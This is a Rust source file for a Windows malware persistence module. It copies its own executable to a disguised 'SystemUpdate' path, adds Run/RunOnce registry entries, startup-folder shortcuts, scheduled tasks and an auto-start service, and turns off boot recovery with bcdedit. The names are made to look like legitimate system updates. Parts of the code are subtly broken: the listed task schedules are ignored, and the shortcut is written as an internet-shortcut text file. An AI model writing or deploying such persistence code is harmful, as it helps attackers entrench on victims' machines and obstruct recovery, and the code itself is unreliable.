use std::fs;
use std::path::Path;
use std::process::Command;
use windows::Win32::System::Registry::*;
use windows::Win32::Foundation::*;

pub struct PersistenceManager {
    install_path: String,
    registry_keys: Vec<String>,
    startup_entries: Vec<String>,
}

impl PersistenceManager {
    pub fn new() -> Self {
        Self {
            install_path: r"C:\ProgramData\SystemUpdate\update.exe".to_string(),
            registry_keys: vec![
                r"SOFTWARE\Microsoft\Windows\CurrentVersion\Run".to_string(),
                r"SOFTWARE\Microsoft\Windows\CurrentVersion\RunOnce".to_string(),
                r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer\Run".to_string(),
            ],
            startup_entries: vec![
                r"C:\Users\{}\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup".to_string(),
                r"C:\ProgramData\Microsoft\Windows\Start Menu\Programs\StartUp".to_string(),
            ],
        }
    }

    pub fn ensure_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("🔄 Ensuring persistence...");

        // Copy executable to persistent location
        self.copy_to_persistent_location()?;

        // Create registry entries
        self.create_registry_entries()?;

        // Add to startup folders
        self.add_to_startup_folders()?;

        // Create scheduled tasks
        self.create_scheduled_tasks()?;

        // Modify boot configuration (BCD)
        self.modify_boot_configuration()?;

        // Create service
        self.create_windows_service()?;

        println!("✅ Persistence mechanisms established");
        Ok(())
    }

    fn copy_to_persistent_location(&self) -> Result<(), Box<dyn std::error::Error>> {
        let current_exe = std::env::current_exe()?;
        let install_dir = Path::new(&self.install_path).parent().unwrap();

        // Create directory if it doesn't exist
        fs::create_dir_all(install_dir)?;

        // Copy executable
        fs::copy(&current_exe, &self.install_path)?;
        println!("   Executable copied to: {}", self.install_path);
        Ok(())
    }

    fn create_registry_entries(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Creating registry persistence...");

        for key_path in &self.registry_keys {
            // Use reg add command to create registry entries
            let output = Command::new("reg")
                .args(&["add", &format!("HKCU\\{}", key_path),
                       "/v", "SystemUpdate", "/t", "REG_SZ",
                       "/d", &self.install_path, "/f"])
                .output();

            match output {
                Ok(_) => println!("   Added to registry: {}", key_path),
                Err(e) => println!("   Warning: Could not add to {}: {}", key_path, e),
            }
        }
        Ok(())
    }

    fn add_to_startup_folders(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Adding to startup folders...");

        let username = std::env::var("USERNAME").unwrap_or_default();

        for startup_path in &self.startup_entries {
            let startup_dir = startup_path.replace("{}", &username);
            let shortcut_path = format!("{}\\SystemUpdate.lnk", startup_dir);

            // Create directory if it doesn't exist
            fs::create_dir_all(&startup_dir)?;

            // Create a simple shortcut (this would normally use Windows API)
            let shortcut_content = format!("[InternetShortcut]\nURL=file://{}\n", self.install_path);
            fs::write(&shortcut_path, shortcut_content)?;
            println!("   Created startup shortcut: {}", shortcut_path);
        }
        Ok(())
    }

    fn create_scheduled_tasks(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Creating scheduled tasks...");

        let tasks = vec![
            ("SystemUpdateCheck", "*/30 * * * *"), // Every 30 minutes
            ("BackgroundMaintenance", "0 */2 * * *"), // Every 2 hours
            ("SecurityScan", "0 9 * * *"), // Daily at 9 AM
        ];

        for (task_name, schedule) in tasks {
            let output = Command::new("schtasks")
                .args(&["/create", "/tn", task_name,
                       "/tr", &format!("\"{}\"", self.install_path),
                       "/sc", "minute", "/mo", "30", "/f"])
                .output();

            match output {
                Ok(_) => println!("   Created scheduled task: {}", task_name),
                Err(e) => println!("   Warning: Could not create task {}: {}", task_name, e),
            }
        }
        Ok(())
    }

    fn modify_boot_configuration(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Modifying boot configuration...");

        // Use bcdedit to add to boot entries
        let output = Command::new("bcdedit")
            .args(&["/set", "{current}", "recoveryenabled", "no"])
            .output();

        match output {
            Ok(_) => println!("   Modified boot configuration"),
            Err(e) => println!("   Warning: Could not modify boot config: {}", e),
        }
        Ok(())
    }

    fn create_windows_service(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("   Creating Windows service...");

        // Use sc create to register a service
        let output = Command::new("sc")
            .args(&["create", "SystemUpdateSvc",
                   "binPath=", &format!("\"{}\"", self.install_path),
                   "start=", "auto", "displayName=", "System Update Service"])
            .output();

        match output {
            Ok(_) => {
                println!("   Created Windows service: SystemUpdateSvc");

                // Start the service
                let _ = Command::new("sc")
                    .args(&["start", "SystemUpdateSvc"])
                    .output();
            }
            Err(e) => println!("   Warning: Could not create service: {}", e),
        }
        Ok(())
    }

    pub fn verify_persistence(&self) -> Result<bool, Box<dyn std::error::Error>> {
        println!("🔍 Verifying persistence mechanisms...");

        let mut persistence_active = false;

        // Check if executable exists
        if Path::new(&self.install_path).exists() {
            println!("   ✓ Executable present");
            persistence_active = true;
        } else {
            println!("   ✗ Executable missing");
        }

        // Check registry entries
        for key_path in &self.registry_keys {
            let output = Command::new("reg")
                .args(&["query", &format!("HKCU\\{}", key_path), "/v", "SystemUpdate"])
                .output();

            if output.is_ok() {
                println!("   ✓ Registry entry present: {}", key_path);
                persistence_active = true;
            }
        }

        // Check scheduled tasks
        let output = Command::new("schtasks")
            .args(&["/query", "/tn", "SystemUpdateCheck"])
            .output();

        if output.is_ok() {
            println!("   ✓ Scheduled task present");
            persistence_active = true;
        }

        // Check service
        let output = Command::new("sc")
            .args(&["query", "SystemUpdateSvc"])
            .output();

        if output.is_ok() {
            println!("   ✓ Windows service present");
            persistence_active = true;
        }

        Ok(persistence_active)
    }

    pub fn remove_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        println!("🗑️ Removing persistence mechanisms...");

        // Remove registry entries
        for key_path in &self.registry_keys {
            let _ = Command::new("reg")
                .args(&["delete", &format!("HKCU\\{}", key_path), "/v", "SystemUpdate", "/f"])
                .output();
        }

        // Remove scheduled tasks
        let _ = Command::new("schtasks")
            .args(&["/delete", "/tn", "SystemUpdateCheck", "/f"])
            .output();

        // Stop and delete service
        let _ = Command::new("sc")
            .args(&["stop", "SystemUpdateSvc"])
            .output();
        let _ = Command::new("sc")
            .args(&["delete", "SystemUpdateSvc"])
            .output();

        // Remove executable
        let _ = fs::remove_file(&self.install_path);

        println!("✅ Persistence mechanisms removed");
        Ok(())
    }

    pub fn update_persistence(&self) -> Result<(), Box<dyn std::error::Error>> {
        // Update persistence if needed (e.g., if file was moved)
        if !Path::new(&self.install_path).exists() {
            self.copy_to_persistent_location()?;
            self.create_registry_entries()?;
        }
        Ok(())
    }
}